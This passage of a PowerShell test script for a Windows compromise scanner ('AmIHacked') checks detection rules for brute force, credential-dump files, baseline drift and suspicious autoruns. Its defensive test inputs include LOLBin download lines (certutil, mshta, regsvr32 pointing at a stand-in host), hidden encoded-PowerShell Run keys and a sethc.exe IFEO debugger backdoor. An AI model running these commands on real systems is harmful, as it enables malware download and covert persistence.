        [PSCustomObject]@{ Name = "Administrateur"; Enabled = $true; Description = "Compte d'utilisateur d'administration"; PasswordLastSet = (Get-Date).AddHours(-2); PasswordRequired = $true; PasswordExpires = $null; SID = [PSCustomObject]@{ Value = "S-1-5-21-1-2-3-500" } }
    }
    $script:Findings = [System.Collections.ArrayList]::new()
    Invoke-AccountsChecks *> $null
    $ridKeys = @($script:Findings | Where-Object { $_.RuleId -like "AIH-ACCT-*" } | ForEach-Object { "$($_.RuleId)=$($_.Key)" })
    Assert-True ($ridKeys -contains "AIH-ACCT-NEW-ACCOUNT=helpdesk" -and $ridKeys -contains "AIH-ACCT-NO-PASSWORD-REQUIRED=helpdesk" -and -not ($ridKeys -match "=Administrateur$")) "Account checks recognise built-in accounts by RID in any language, not by name or description" ($ridKeys -join ", ")

    Write-TestHeader "Brute Force Thresholds"
    . $quietAccounts
    $bfCases = @(@{ N = 9; Sev = $null }, @{ N = 10; Sev = "WARNING" }, @{ N = 49; Sev = "WARNING" }, @{ N = 50; Sev = "CRITICAL" })
    $bfWrong = foreach ($bfCase in $bfCases) {
        $script:BfCount = $bfCase.N
        function Get-WinEvent {
            param([string]$LogName, [string]$FilterXPath, [hashtable]$FilterHashtable, [int]$MaxEvents)
            if ($FilterXPath -notmatch 'EventID=4625\]') { return }
            foreach ($i in 1..$script:BfCount) {
                $evt = [PSCustomObject]@{ TimeCreated = (Get-Date).AddMinutes(-$i) }
                $evt | Add-Member -MemberType ScriptMethod -Name ToXml -Value { '<Event><EventData><Data Name="TargetUserName">bob</Data><Data Name="IpAddress">198.51.100.20</Data><Data Name="LogonType">3</Data><Data Name="SubStatus">0xc000006a</Data></EventData></Event>' }
                $evt
            }
        }
        $script:Findings = [System.Collections.ArrayList]::new()
        Invoke-AccountsChecks *> $null
        $bf = @($script:Findings | Where-Object { $_.RuleId -eq "AIH-ACCT-BRUTE-FORCE" })
        $ok = if ($bfCase.Sev) { $bf.Count -eq 1 -and $bf[0].Severity -eq $bfCase.Sev } else { $bf.Count -eq 0 }
        if (-not $ok) { "$($bfCase.N) failures: $(@($bf | ForEach-Object Severity) -join ',')" }
    }
    Assert-True (@($bfWrong).Count -eq 0) "Brute force: 9 failures from one IP is nothing, 10-49 WARNING, 50+ CRITICAL" (@($bfWrong) -join "; ")

    Write-TestHeader "Credential Dump Artifacts"
    . $quietAccounts
    function Get-WinEvent { }
    $artLocal = Join-Path $testTempDir "artifact local"
    $artTemp = Join-Path $artLocal "Temp"
    New-Item -ItemType Directory -Path $artTemp -Force | Out-Null
    $dmp = [System.IO.File]::Create((Join-Path $artTemp "lsass.dmp")); $dmp.SetLength(11MB); $dmp.Dispose()
    "small" | Set-Content (Join-Path $artTemp "small.dmp")
    "hive" | Set-Content (Join-Path $artTemp "SAM")
    "ntds" | Set-Content (Join-Path $artTemp "ntds.dit")
    $savedTemp = $env:TEMP; $savedLocal = $env:LOCALAPPDATA
    try {
        $env:TEMP = $artTemp; $env:LOCALAPPDATA = $artLocal
        $script:Findings = [System.Collections.ArrayList]::new()
        Invoke-AccountsChecks *> $null
    } finally {
        $env:TEMP = $savedTemp; $env:LOCALAPPDATA = $savedLocal
    }
    $artCounts = @("AIH-ACCT-MEMORY-DUMP", "AIH-ACCT-HIVE-COPY", "AIH-ACCT-NTDS-COPY") | ForEach-Object { $r = $_; "$r=$(@($script:Findings | Where-Object { $_.RuleId -eq $r -and "$($_.Key)" -like "$artTemp*" }).Count)" }
    Assert-True (($artCounts -join ",") -eq "AIH-ACCT-MEMORY-DUMP=1,AIH-ACCT-HIVE-COPY=1,AIH-ACCT-NTDS-COPY=1") "A large .dmp, a SAM copy and an ntds.dit in TEMP are each reported once; a small .dmp is not" ($artCounts -join ",")

    Write-TestHeader "Security Log Access Denied"
    . $quietAccounts
    function Get-WinEvent { throw [System.UnauthorizedAccessException]::new("Attempted to perform an unauthorized operation.") }
    $script:Findings = [System.Collections.ArrayList]::new()
    Invoke-AccountsChecks *> $null
    Assert-True (@($script:Findings | Where-Object { $_.Title -eq "Event Log Access Denied" }).Count -eq 1) "Unreadable Security log is reported instead of silently skipped"

    Write-TestHeader "Baseline Tasks and Exclusions"
    $mockBaseline = Join-Path $testTempDir "mock_baseline.json"
    @{
        Timestamp = (Get-Date).ToString("o"); ListeningPorts = @(); Services = @(); LocalAccounts = @(); RunKeys = @()
        ScheduledTasks = @(@{ Name = "MockTask"; Path = "\"; Actions = @(@{ Execute = "a.exe"; Arguments = "" }) })
        DefenderExclusions = @{ Paths = @("C:\Known"); Processes = @(); Extensions = @() }
    } | ConvertTo-Json -Depth 5 | Set-Content $mockBaseline -Encoding UTF8
    function Get-ScheduledTask {
        [PSCustomObject]@{ TaskName = "MockTask"; TaskPath = "\"; State = "Ready"; Actions = @([PSCustomObject]@{ Execute = "b.exe"; Arguments = "" }) }
        [PSCustomObject]@{ TaskName = "NewTask"; TaskPath = "\"; State = "Ready"; Actions = @([PSCustomObject]@{ Execute = "c.exe"; Arguments = "-x" }) }
    }
    function Get-MpPreference { [PSCustomObject]@{ ExclusionPath = @("C:\Known", "C:\Evil"); ExclusionProcess = $null; ExclusionExtension = $null } }
    $script:Findings = [System.Collections.ArrayList]::new()
    Compare-Baseline -BaselinePath $mockBaseline *> $null
    Assert-True (@($script:Findings | Where-Object { $_.Title -eq "New Scheduled Task: \NewTask" }).Count -eq 1) "Task registered after the baseline is reported"
    Assert-True (@($script:Findings | Where-Object { $_.Title -eq "Scheduled Task Action Changed: \MockTask" }).Count -eq 1) "Changed task action is reported"
    Assert-True (@($script:Findings | Where-Object { $_.Title -eq "New Defender Exclusion (Path): C:\Evil" }).Count -eq 1 -and
                 @($script:Findings | Where-Object { $_.Title -like "New Defender Exclusion*Known" }).Count -eq 0) "New Defender exclusion is reported, baseline one is not"
    $legacyBaseline = Join-Path $testTempDir "legacy_baseline.json"
    @{ Timestamp = (Get-Date).ToString("o"); ListeningPorts = @(); Services = @(); LocalAccounts = @(); RunKeys = @() } | ConvertTo-Json | Set-Content $legacyBaseline -Encoding UTF8
    $script:Findings = [System.Collections.ArrayList]::new()
    $legacyOut = Compare-Baseline -BaselinePath $legacyBaseline *>&1 | Out-String
    Assert-True ($legacyOut -notmatch "Could not compare baseline" -and @($script:Findings | Where-Object { $_.Title -like "New Scheduled Task*" }).Count -eq 0) "Baseline without task/exclusion keys still loads"

    Write-TestHeader "Command Line Rules"
    $clCases = @(
        @("C:\Users\u\AppData\Local\Temp\a.exe", "Autorun", "CRITICAL"),
        @("C:\Users\u\AppData\Local\Temp\a.exe", "Task", "CRITICAL"),
        @("powershell.exe -enc AAAA", "Autorun", "CRITICAL"),
        @("powershell.exe -NoProfile -WindowStyle Hidden -File x.ps1", "Task", "CRITICAL"),
        @("mshta.exe http://x/a.hta", "Autorun", "WARNING"),
        @("certutil.exe -urlcache -f http://x/a a.exe", "Autorun", "WARNING"),
        @("regsvr32.exe /s /u /i:http://x/a.sct scrobj.dll", "Task", "WARNING"),
        @("C:\Users\u\AppData\Local\Discord\Update.exe --processStart Discord.exe", "Autorun", "INFO"),
        @("C:\Users\u\AppData\Roaming\x\x.exe", "Task", "WARNING"),
        @("cmd /c ec^ho hi", "Autorun", "WARNING"),
        @("%windir%\system32\sc.exe start w32time", "Task", "INFO"),
        @("C:\Program Files\App\app.exe --minimized", "Autorun", "INFO"),
        @("powershell.exe -ec AAAA", "Task", "CRITICAL"),
        @("powershell /EncodedCommand AAAA", "Autorun", "CRITICAL"),
        @("pwsh.exe -w hidden -c Get-Date", "Task", "CRITICAL"),
        @("powershell -WindowStyle h -File x.ps1", "Autorun", "CRITICAL"),
        @("powershell.exe -ExecutionPolicy RemoteSigned -File C:\Scripts\backup.ps1", "Task", "INFO")
    )
    $clWrong = @($clCases | Where-Object { (Get-CommandLineRisk -CommandLine $_[0] -Context $_[1]).Severity -ne $_[2] } | ForEach-Object { "$($_[1]) '$($_[0])' -> $((Get-CommandLineRisk -CommandLine $_[0] -Context $_[1]).Severity)" })
    Assert-True ($clWrong.Count -eq 0) "Autorun and task command lines are classified by one shared rule table" ($clWrong -join " | ")

    Write-TestHeader "Run Key Entries"
    function Get-ItemProperty { [CmdletBinding()] param([Parameter(Position = 0)][string]$Path) if ($Path -eq "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run") { [PSCustomObject]@{ PSPath = "x"; PSParentPath = "y"; "(default)" = ""; App = "C:\a.exe" } } }
    $runEntries = @(Get-RunKeyEntry)
    Remove-Item Function:\Get-ItemProperty
    Assert-True ($runEntries.Count -eq 1 -and $runEntries[0].Name -eq "App" -and $runEntries[0].Key -eq "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -and $runEntries[0].Value -eq "C:\a.exe") "Get-RunKeyEntry returns Run values only (no PS* properties or default value)" (($runEntries | ForEach-Object { "$($_.Key)|$($_.Name)" }) -join ", ")

    Write-TestHeader "Baseline Ports, Services, Accounts And Run Keys"
    # One mocked system state, exported and then compared after changes
    $script:MockState = @{
        Ports    = @(135, 445, 50001)
        Services = @("KnownSvc")
        Users    = @("alice")
        Run      = @{ "OneDrive" = "C:\OneDrive.exe" }
        Admins   = @("S-1-5-21-1-2-3-500")
        Startup  = @("C:\Users\u\Startup\notes.lnk")
        Certs    = @("AAAA1111")
        Ifeo     = @()
        Wmi      = @("SCM Event Log Filter -> SCM Event Log Consumer")
    }
    function Get-BaselineAdminMember { $script:MockState.Admins }
    function Get-BaselineStartupItem { $script:MockState.Startup }
    function Get-BaselineRootCertificate { $script:MockState.Certs }
    function Get-BaselineIfeoDebugger { $script:MockState.Ifeo }
    function Get-BaselineWmiSubscription { $script:MockState.Wmi }
    function Get-ScheduledTask { [CmdletBinding()] param() }
    function Get-MpPreference { [CmdletBinding()] param() [PSCustomObject]@{ ExclusionPath = @(); ExclusionProcess = @(); ExclusionExtension = @() } }
    function Get-NetTCPConnection { [CmdletBinding()] param([string]$State) foreach ($p in $script:MockState.Ports) { [PSCustomObject]@{ LocalPort = $p; LocalAddress = "0.0.0.0"; OwningProcess = 4 } } }
    function Get-CimInstance { [CmdletBinding()] param([Parameter(Position = 0)][string]$ClassName) if ($ClassName -eq "Win32_Service") { foreach ($n in $script:MockState.Services) { [PSCustomObject]@{ Name = $n; DisplayName = $n; PathName = "C:\svc\$n.exe"; StartName = "LocalSystem"; StartMode = "Auto" } } } }
    function Get-LocalUser { [CmdletBinding()] param() foreach ($n in $script:MockState.Users) { [PSCustomObject]@{ Name = $n; Enabled = $true; SID = "S-1-5-21-1-2-3-1001" } } }
    function Get-ItemProperty {
        [CmdletBinding()] param([Parameter(Position = 0)][string]$Path, [string]$Name)
        if ($Path -ne "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run") { return }
        $o = [PSCustomObject]@{ PSPath = "mock" }
        foreach ($k in $script:MockState.Run.Keys) { $o | Add-Member -NotePropertyName $k -NotePropertyValue $script:MockState.Run[$k] }
        $o
    }
    $stateBaseline = Join-Path $testTempDir "state_baseline.json"
    [void](Export-Baseline -FilePath $stateBaseline *> $null)
    $script:Findings = [System.Collections.ArrayList]::new()
    Compare-Baseline -BaselinePath $stateBaseline *> $null
    $unchanged = @($script:Findings | Where-Object { $_.RuleId -like "AIH-BASE-NEW-*" })
    Assert-True ($unchanged.Count -eq 0) "Comparing an unchanged system with its own baseline reports nothing" (($unchanged | ForEach-Object Title) -join ", ")
    $script:MockState.Ports += @(4444, 60000)
    $script:MockState.Services += "EvilSvc"
    $script:MockState.Users += "backdoor"
    $script:MockState.Run["Updater"] = "C:\Users\Public\u.exe"
    $script:MockState.Admins += "S-1-5-21-1-2-3-1009"
    $script:MockState.Startup += "C:\Users\u\Startup\evil.exe"
    $script:MockState.Certs += "BBBB2222"
    $script:MockState.Ifeo += "sethc.exe=C:\Windows\System32\cmd.exe"
    $script:MockState.Wmi += "Evil Filter -> Evil Consumer"
    $script:Findings = [System.Collections.ArrayList]::new()
    Compare-Baseline -BaselinePath $stateBaseline *> $null
    $byRule = { param($r) @($script:Findings | Where-Object { $_.RuleId -eq $r }) }
    $baseOk = ((& $byRule "AIH-BASE-NEW-PORT").Key -join ",") -eq "4444" -and
              ((& $byRule "AIH-BASE-NEW-SERVICE").Key -join ",") -eq "EvilSvc" -and
              ((& $byRule "AIH-BASE-NEW-ACCOUNT").Key -join ",") -eq "backdoor" -and (& $byRule "AIH-BASE-NEW-ACCOUNT")[0].Severity -eq "CRITICAL" -and
              ((& $byRule "AIH-BASE-NEW-AUTORUN").Key -join ",") -eq "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run\Updater"
    Assert-True $baseOk "New port (not ephemeral), service, account (CRITICAL) and Run value are each reported once; known ones are not" (($script:Findings | Where-Object { $_.RuleId -like "AIH-BASE-NEW-*" } | ForEach-Object { "$($_.RuleId)=$($_.Key)" }) -join ", ")
    $extraOk = ((& $byRule "AIH-BASE-NEW-ADMIN").Key -join ",") -eq "S-1-5-21-1-2-3-1009" -and (& $byRule "AIH-BASE-NEW-ADMIN")[0].Severity -eq "CRITICAL" -and
               ((& $byRule "AIH-BASE-NEW-STARTUP-ITEM").Key -join ",") -eq "C:\Users\u\Startup\evil.exe" -and
               ((& $byRule "AIH-BASE-NEW-ROOT-CERT").Key -join ",") -eq "BBBB2222" -and
               ((& $byRule "AIH-BASE-NEW-IFEO-DEBUGGER").Key -join ",") -eq "sethc.exe=C:\Windows\System32\cmd.exe" -and
               ((& $byRule "AIH-BASE-NEW-WMI-SUBSCRIPTION").Key -join ",") -eq "Evil Filter -> Evil Consumer"
    Assert-True $extraOk "New Administrators members, Startup items, root certificates, IFEO debuggers and WMI subscriptions are each reported once" (($script:Findings | Where-Object { $_.RuleId -like "AIH-BASE-NEW-*" } | ForEach-Object { "$($_.RuleId)=$($_.Key)" }) -join ", ")

    Write-TestHeader "Baseline Changes To Known Items"
    $script:KState = @{ SvcPath = "C:\svc\good.exe"; Run = "C:\app\app.exe"; Enabled = $false; Extra = $false }
    function Get-NetTCPConnection { [CmdletBinding()] param([string]$State) }
    function Get-CimInstance { [CmdletBinding()] param([Parameter(Position = 0)][string]$ClassName, [string]$Namespace)
        if ($ClassName -eq "Win32_Service") {
            [PSCustomObject]@{ Name = "GoodSvc"; DisplayName = "Good"; PathName = $script:KState.SvcPath; StartName = "LocalSystem"; StartMode = "Auto" }
            [PSCustomObject]@{ Name = "AarSvc"; DisplayName = "Agent Activation"; PathName = "C:\Windows\system32\svchost.exe -k AarSvcGroup"; StartName = "LocalSystem"; StartMode = "Manual" }
            [PSCustomObject]@{ Name = "AarSvc_$(if ($script:KState.Extra) { 'beef1' } else { 'cafe1' })"; DisplayName = "Agent Activation"; PathName = "C:\Windows\system32\svchost.exe -k AarSvcGroup"; StartName = "LocalSystem"; StartMode = "Manual" }
            if ($script:KState.Extra) { [PSCustomObject]@{ Name = "Updater_c0ffee"; DisplayName = "x"; PathName = "C:\Users\Public\u.exe"; StartName = "LocalSystem"; StartMode = "Auto" } }
        } }
    function Get-LocalUser { [CmdletBinding()] param() [PSCustomObject]@{ Name = "guest2"; Enabled = $script:KState.Enabled; SID = [PSCustomObject]@{ Value = "S-1-5-21-1-2-3-1100" } } }
    function Get-ItemProperty { [CmdletBinding()] param([Parameter(Position = 0)][string]$Path, [string]$Name)
        if ($Path -eq "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run") { [PSCustomObject]@{ App = $script:KState.Run } } }
    function Get-ScheduledTask { [CmdletBinding()] param() }
    function Get-MpPreference { [CmdletBinding()] param() [PSCustomObject]@{ ExclusionPath = @(); ExclusionProcess = @(); ExclusionExtension = @() } }
    function Get-BaselineAdminMember { }; function Get-BaselineStartupItem { }; function Get-BaselineRootCertificate { }; function Get-BaselineIfeoDebugger { }; function Get-BaselineWmiSubscription { }
    $kBaseline = Join-Path $testTempDir "known_items_baseline.json"
    [void](Export-Baseline -FilePath $kBaseline *> $null)
    $script:KState.SvcPath = "C:\Users\Public\other.exe"; $script:KState.Run = "C:\Users\Public\other.exe"; $script:KState.Enabled = $true; $script:KState.Extra = $true
    $script:Findings = [System.Collections.ArrayList]::new()
    Compare-Baseline -BaselinePath $kBaseline *> $null
    $kf = @($script:Findings | ForEach-Object { "$($_.RuleId)=$($_.Key)" })
    Assert-True ($kf -contains "AIH-BASE-SERVICE-CHANGED=GoodSvc" -and $kf -contains "AIH-BASE-AUTORUN-CHANGED=HKCU:\Software\Microsoft\Windows\CurrentVersion\Run\App" -and $kf -contains "AIH-BASE-ACCOUNT-ENABLED=guest2") "A changed service path, a changed Run value and a re-enabled account are reported" ($kf -join ", ")
    Assert-True ($kf -contains "AIH-BASE-NEW-SERVICE=Updater_c0ffee" -and -not ($kf -match "AarSvc_")) "Per-user service instances of a known service are skipped; other names with a hex suffix are not" ($kf -join ", ")
    Set-Content (Join-Path $testTempDir "truncated_baseline.json") '{ "Timestamp": "2026-01-01T00:00:00Z", "Services": [ '
    $script:Findings = [System.Collections.ArrayList]::new()
    Compare-Baseline -BaselinePath (Join-Path $testTempDir "truncated_baseline.json") *> $null
    Assert-True (@($script:Findings | Where-Object { $_.RuleId -eq "AIH-BASE-UNREADABLE" -and $_.Severity -eq "WARNING" }).Count -eq 1) "A baseline that cannot be parsed is reported"
    Assert-True ($script:RunKeyPaths -contains "HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run" -and $script:RunKeyPaths -contains "HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run") "32-bit and policy Run keys are checked"
    Remove-Item Function:\Get-NetTCPConnection, Function:\Get-CimInstance, Function:\Get-LocalUser, Function:\Get-ItemProperty, Function:\Get-ScheduledTask, Function:\Get-MpPreference
    . "$repoRoot\lib\Helpers.ps1"

    Write-TestHeader "Baseline Integrity"
    $goodHash = (Get-FileHash $legacyBaseline -Algorithm SHA256).Hash
    $script:Findings = [System.Collections.ArrayList]::new()
    Compare-Baseline -BaselinePath $legacyBaseline -ExpectedHash $goodHash.ToLower() *> $null
    Assert-True (@($script:Findings | Where-Object { $_.Title -like "Baseline Hash Mismatch*" }).Count -eq 0) "Matching -BaselineHash (any case) is accepted"
    $script:Findings = [System.Collections.ArrayList]::new()
    Compare-Baseline -BaselinePath $legacyBaseline -ExpectedHash ("0" * 64) *> $null
    Assert-True (@($script:Findings | Where-Object { $_.Title -eq "Baseline Hash Mismatch" }).Count -eq 1 -and $script:Findings.Count -eq 1) "Mismatched -BaselineHash raises a WARNING and skips the comparison"
    $staleBaseline = Join-Path $testTempDir "stale_baseline.json"
    @{ Timestamp = (Get-Date).AddDays(-3).ToString("o"); ListeningPorts = @(); Services = @(); LocalAccounts = @(); RunKeys = @() } | ConvertTo-Json | Set-Content $staleBaseline -Encoding UTF8
    $script:Findings = [System.Collections.ArrayList]::new()
    Compare-Baseline -BaselinePath $staleBaseline *> $null
    Assert-True (@($script:Findings | Where-Object { $_.Title -eq "Baseline Modified After Creation" }).Count -eq 1) "Baseline written after its embedded timestamp is reported"
    $script:Findings = [System.Collections.ArrayList]::new()
    Compare-Baseline -BaselinePath $legacyBaseline *> $null
    Assert-True (@($script:Findings | Where-Object { $_.Title -eq "Baseline Modified After Creation" }).Count -eq 0) "Fresh baseline is not reported as modified"
    $script:Config = @{}
    $script:Findings = $null

    # 1. Double-extension file in temp
    Write-TestHeader "Double Extension File"
    $doubleExtFile = Join-Path $testTempDir "invoice.pdf.exe"
    "This is not a real executable" | Set-Content $doubleExtFile
    Write-Host "  [SETUP] Created: $doubleExtFile"

    # 2. Stealer-pattern filename
    Write-TestHeader "Stealer Output Pattern"
    $stealerFile = Join-Path $env:TEMP "passwords.txt"
    # The detection needs this exact name in TEMP: keep a user's own file aside and put it back afterwards
    $stealerBackup = $null
    if (Test-Path -LiteralPath $stealerFile) {
        $stealerBackup = "$stealerFile.aih-backup-$(Get-Random)"
        Move-Item -LiteralPath $stealerFile -Destination $stealerBackup
    }
    "mock stealer output for testing" | Set-Content $stealerFile
    $script:CleanupActions.Add({
        Remove-Item $stealerFile -Force -ErrorAction SilentlyContinue
        if ($stealerBackup) { Move-Item -LiteralPath $stealerBackup -Destination $stealerFile -Force }
    }) | Out-Null
    Write-Host "  [SETUP] Created: $stealerFile"

    # 3. Suspicious autorun entry (in a safe test-only location)
    Write-TestHeader "Suspicious Autorun Entry"
    $testRunKeyPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
    if (-not (Test-Path $testRunKeyPath)) {
        # Fresh profiles (e.g. CI runners) may not have the Run key yet; remove it again only if we created it
        New-Item -Path $testRunKeyPath -Force | Out-Null
        $script:CleanupActions.Add({ Remove-Item -Path $testRunKeyPath -ErrorAction SilentlyContinue }) | Out-Null
    }
    $testRunKeyName = "AmIHackedTestEntry_$(Get-Random)"
    $testRunKeyValue = "powershell.exe -enc VGVzdA== -WindowStyle Hidden"
    try {
        Set-ItemProperty -Path $testRunKeyPath -Name $testRunKeyName -Value $testRunKeyValue -ErrorAction Stop
        $script:CleanupActions.Add({ Remove-ItemProperty -Path $testRunKeyPath -Name $testRunKeyName -ErrorAction SilentlyContinue }) | Out-Null
        Write-Host "  [SETUP] Created Run key: $testRunKeyName"
    } catch {
        Write-Host "  [SKIP] Could not create Run key: $_" -ForegroundColor Yellow
    }

    # 4. Autorun matching both a CRITICAL rule (Temp path) and a WARNING rule (wscript)
    $testRunKeyName2 = "AmIHackedTestMixed_$(Get-Random)"
    try {
        Set-ItemProperty -Path $testRunKeyPath -Name $testRunKeyName2 -Value 'wscript.exe C:\Users\Public\AppData\Local\Temp\a.vbs' -ErrorAction Stop
        $script:CleanupActions.Add({ Remove-ItemProperty -Path $testRunKeyPath -Name $testRunKeyName2 -ErrorAction SilentlyContinue }) | Out-Null
        Write-Host "  [SETUP] Created Run key: $testRunKeyName2"
    } catch {
        Write-Host "  [SKIP] Could not create Run key: $_" -ForegroundColor Yellow
    }

    # ── Run the scan ─────────────────────────────────────────────────────────────

    Write-Host "`n  Running AmIHacked.ps1 -ExportJson -Offline -CreateBaseline -Force..." -ForegroundColor White

    $outputDir = Join-Path $testTempDir "reports"
    New-Item -ItemType Directory -Path $outputDir -Force | Out-Null

    try {
        & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $outputDir -ExportJson -ExportSarif -Offline -CreateBaseline -Force -CIMode -SkipModules @() *>&1 | Out-Null
    } catch {
        Write-Host "  [ERROR] Scan failed: $_" -ForegroundColor Red
    }

    # ── Validate JSON output ────────────────────────────────────────────────────

    $jsonFiles = Get-ChildItem $outputDir -Filter "*.json" -ErrorAction SilentlyContinue | Where-Object { $_.Name -ne "baseline_latest.json" -and $_.Name -notlike "*.map.json" }
    if (-not $jsonFiles) {
        Write-Host "`n  [FATAL] No JSON output found. Cannot validate." -ForegroundColor Red
        $script:TestsFailed++
    } else {
        $jsonFile = $jsonFiles | Sort-Object LastWriteTime -Descending | Select-Object -First 1
        Write-Host "`n  Validating: $($jsonFile.FullName)" -ForegroundColor White

        $results = Get-Content $jsonFile.FullName -Raw | ConvertFrom-Json

        Write-TestHeader "JSON Export Format"
        $jsonBytes = [System.IO.File]::ReadAllBytes($jsonFile.FullName)
        $jsonRaw = [System.Text.Encoding]::UTF8.GetString($jsonBytes)
        $hasBom = ($jsonBytes.Length -ge 3 -and $jsonBytes[0] -eq 0xEF -and $jsonBytes[1] -eq 0xBB -and $jsonBytes[2] -eq 0xBF)
        Assert-True (-not $hasBom) "JSON export is UTF-8 without BOM"
        Assert-True ($results.SchemaVersion -eq 3 -and $results.Verdict -in @("CLEAN", "CAUTION", "SUSPICIOUS", "COMPROMISED", "INCOMPLETE")) "The JSON export carries SchemaVersion and the verdict"
        Assert-True ($jsonRaw -notmatch '\\/Date\(' -and $jsonRaw -match '"ScanTime":\s*"\d{4}-\d{2}-\d{2}T' -and $jsonRaw -match '"Timestamp":\s*"\d{4}-\d{2}-\d{2}T') "JSON export writes dates as ISO 8601 strings"
        $findings = $results.Findings

        Write-Host "  Total findings: $($findings.Count)" -ForegroundColor DarkGray

        # Validate expected detections
        Assert-FindingExists -Findings $findings -TitlePattern "Suspicious Autorun:.*$testRunKeyName" -TestName "Detected suspicious autorun with encoded PS"

        $mixedAutorun = @($findings | Where-Object { $_.Title -eq "Suspicious Autorun: $testRunKeyName2" })
        Assert-True ($mixedAutorun.Count -eq 1 -and $mixedAutorun[0].Severity -eq "CRITICAL") "Autorun matching CRITICAL and WARNING rules stays CRITICAL" "got: $(($mixedAutorun | Select-Object -ExpandProperty Severity) -join ',')"

        Assert-FindingExists -Findings $findings -TitlePattern "Stealer Output File.*passwords" -TestName "Detected stealer output file pattern"

        $doubleExtFinding = @($findings | Where-Object { $_.Title -eq "Suspicious File in Temp: invoice.pdf.exe" -and $_.Description -match "Double extension" })
        Assert-True ($doubleExtFinding.Count -ge 1 -and @($doubleExtFinding | Where-Object { $_.Severity -ne "CRITICAL" }).Count -eq 0) "Detected double-extension file (invoice.pdf.exe) as CRITICAL" "$($doubleExtFinding.Count) matching findings"

        $placeholderFindings = @($findings | Where-Object { $_.Title -match '^Defender Exclusion \(\w+\): N/A:' })
        Assert-True ($placeholderFindings.Count -eq 0) "No Defender Exclusion finding from the non-admin placeholder" "$($placeholderFindings.Count) found"

        Write-TestHeader "Light Evidence (scan)"
        $evTemp = @($findings | Where-Object { $_.Title -eq "Suspicious File in Temp: invoice.pdf.exe" } | Select-Object -First 1)
        Assert-True ($evTemp.Count -eq 1 -and $evTemp[0].Evidence.Sha256 -match '^[0-9A-F]{64}$') "A temp-file finding from a real scan carries file evidence with a SHA-256" "evidence: $($evTemp[0].Evidence | ConvertTo-Json -Compress -Depth 4)"
        $noEvDir = Join-Path $testTempDir "reports_noevidence"
        New-Item -ItemType Directory -Path $noEvDir -Force | Out-Null
        & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $noEvDir -Offline -CIMode -ExportJson -NoEvidence -Modules FileSystem -SkipModules Baseline *>&1 | Out-Null
        $noEvJson = Get-ChildItem $noEvDir -Filter "AmIHacked_*.json" -ErrorAction SilentlyContinue | Where-Object { $_.Name -notlike "*.map.json" } | Select-Object -First 1
        $noEvFindings = if ($noEvJson) { @((Get-Content $noEvJson.FullName -Raw | ConvertFrom-Json).Findings) } else { @() }
        Assert-True ($noEvFindings.Count -gt 0 -and @($noEvFindings | Where-Object { $_.PSObject.Properties['Evidence'] }).Count -eq 0) "-NoEvidence leaves every finding without Evidence" "findings=$($noEvFindings.Count)"

        Write-TestHeader "Export Schema 3 (scan)"
        Assert-True ($findings.Count -gt 0 -and @($findings | Where-Object { $_.FindingId -notmatch '^[0-9a-f]{8}([0-9a-f]{4})?$' }).Count -eq 0) "Every JSON finding has a FindingId" "findings=$($findings.Count)"
        Assert-True ($findings.Count -gt 0 -and @($findings | Where-Object { -not $_.PSObject.Properties['Response'] }).Count -eq 0) "Every JSON finding has a Response property (null until a response exists)"
        $evJson = @($findings | Where-Object { $_.PSObject.Properties['Evidence'] -and $_.Evidence })
        Assert-True ($evJson.Count -ge 1) "JSON findings carry Evidence for warning and critical findings" "with evidence=$($evJson.Count)"
        $sarifFile = Get-ChildItem $outputDir -Filter "*.sarif" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 1
        $sarifScan = if ($sarifFile) { [System.IO.File]::ReadAllText($sarifFile.FullName) | ConvertFrom-Json } else { $null }
        $sarifResults = if ($sarifScan) { @($sarifScan.runs[0].results) } else { @() }
        Assert-True ($sarifResults.Count -gt 0 -and @($sarifResults | Where-Object { $_.properties.findingId -notmatch '^[0-9a-f]{8}([0-9a-f]{4})?$' }).Count -eq 0) "Every SARIF result carries properties.findingId" "results=$($sarifResults.Count)"
        $sarifIds = @($sarifResults | ForEach-Object { $_.properties.findingId }) | Sort-Object
        $jsonIds = @($findings | ForEach-Object { $_.FindingId }) | Sort-Object
        Assert-True (($sarifIds -join ',') -eq ($jsonIds -join ',')) "SARIF finding IDs match the JSON finding IDs"
        Assert-True (@($sarifResults | Where-Object { $_.properties.evidence }).Count -ge 1) "SARIF results carry properties.evidence when a finding has it"
        $sarifRaw = if ($sarifFile) { [System.IO.File]::ReadAllText($sarifFile.FullName) } else { "" }
        $identityLeaks = @()
        foreach ($identity in @($env:USERNAME, $env:COMPUTERNAME) | Where-Object { $_ -and $_.Length -ge 4 }) {
            $needle = [regex]::Escape($identity)
            if ($jsonRaw -match "(?i)(\\\\|\\|/)$needle(\\|/|""|\b)" -or $sarifRaw -match "(?i)(\\\\|\\|/)$needle(\\|/|""|\b)" -or $jsonRaw -match "(?i)""(UserName|ComputerName)"":\s*""[^""]*$needle") { $identityLeaks += "identity" }
        }
        Assert-True ($identityLeaks.Count -eq 0) "The redacted JSON and SARIF exports contain no real user or computer name"

        Write-TestHeader "Finding Map (scan)"
        $mapFiles = @(Get-ChildItem $outputDir -Filter "*_findings.map.json" -ErrorAction SilentlyContinue)
        Assert-True ($mapFiles.Count -ge 1) "A scan writes AmIHacked_<timestamp>_findings.map.json next to the report"
        if ($mapFiles.Count -ge 1) {
            $mapScan = @([System.IO.File]::ReadAllText($mapFiles[0].FullName) | ConvertFrom-Json)
            $mapKeys = @($mapScan | Where-Object { $_.Key -like "*$testRunKeyName*" })
            Assert-True ($mapKeys.Count -ge 1 -and @($mapScan | Where-Object { -not $_.FindingId -or -not $_.RuleId }).Count -eq 0) "The finding map lists every finding with its ID and rule, and holds real keys" "$($mapScan.Count) entries"
            Assert-True (@($findings | Where-Object { $_.FindingId -notmatch '^[0-9a-f]{8}([0-9a-f]{4})?$' }).Count -eq 0) "Every exported finding carries a FindingId"
